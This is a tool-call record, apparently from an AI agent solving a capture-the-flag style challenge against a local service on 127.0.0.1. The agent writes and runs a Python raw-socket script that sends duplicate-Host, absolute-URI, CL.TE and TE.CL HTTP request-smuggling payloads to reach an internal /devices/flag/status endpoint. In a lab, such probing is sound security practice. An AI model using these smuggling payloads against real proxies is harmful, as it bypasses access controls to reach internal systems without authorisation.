# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","accepted-exit-codes":"0","directly_call_reason":"用原始 socket 测试重复 Host、绝对 URI 与 CL/TE 走私基础变体，观察代理链解析差异","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"cat \u003e /tmp/probe1.py \u003c\u003c'PY'\nimport socket, time\n\ndef send(name, data, wait=2.0):\n    print('='*20, name, '='*20)\n    s=socket.create_connection(('127.0.0.1',32974), timeout=5)\n    s.settimeout(wait)\n    s.sendall(data if isinstance(data,bytes) else data.encode())\n    out=b''\n    t0=time.time()\n    try:\n        while time.time()-t0 \u003c wait:\n            b=s.recv(65535)\n            if not b: break\n            out+=b\n            if len(out)\u003e200000: break\n    except socket.timeout:\n        pass\n    s.close()\n    print(out.decode('latin1')[:1500])\n\nsmuggle='GET /devices/flag/status HTTP/1.1\\r\\nHost: internal.router\\r\\n\\r\\n'\n\nsend('dup_host', 'GET /devices/flag/status HTTP/1.1\\r\\nHost: 127.0.0.1:32974\\r\\nHost: internal.router\\r\\nConnection: close\\r\\n\\r\\n')\n\nsend('absolute_uri', 'GET http://internal.router/devices/flag/status HTTP/1.1\\r\\nHost: 127.0.0.1:32974\\r\\nConnection: close\\r\\n\\r\\n')\n\nsend('CL_TE', 'POST /login HTTP/1.1\\r\\nHost: 127.0.0.1:32974\\r\\nContent-Length: 6\\r\\nTransfer-Encoding: chunked\\r\\nConnection: keep-alive\\r\\n\\r\\n0\\r\\n\\r\\n'+smuggle)\n\nsend('TE_CL', 'POST /login HTTP/1.1\\r\\nHost: 127.0.0.1:32974\\r\\nContent-Length: 4\\r\\nTransfer-Encoding: chunked\\r\\nConnection: keep-alive\\r\\n\\r\\n5c\\r\\n'+smuggle+'0\\r\\n\\r\\n')\nPY\npython3 /tmp/probe1.py","timeout":60},"identifier":"raw_probe_smuggling"}
```

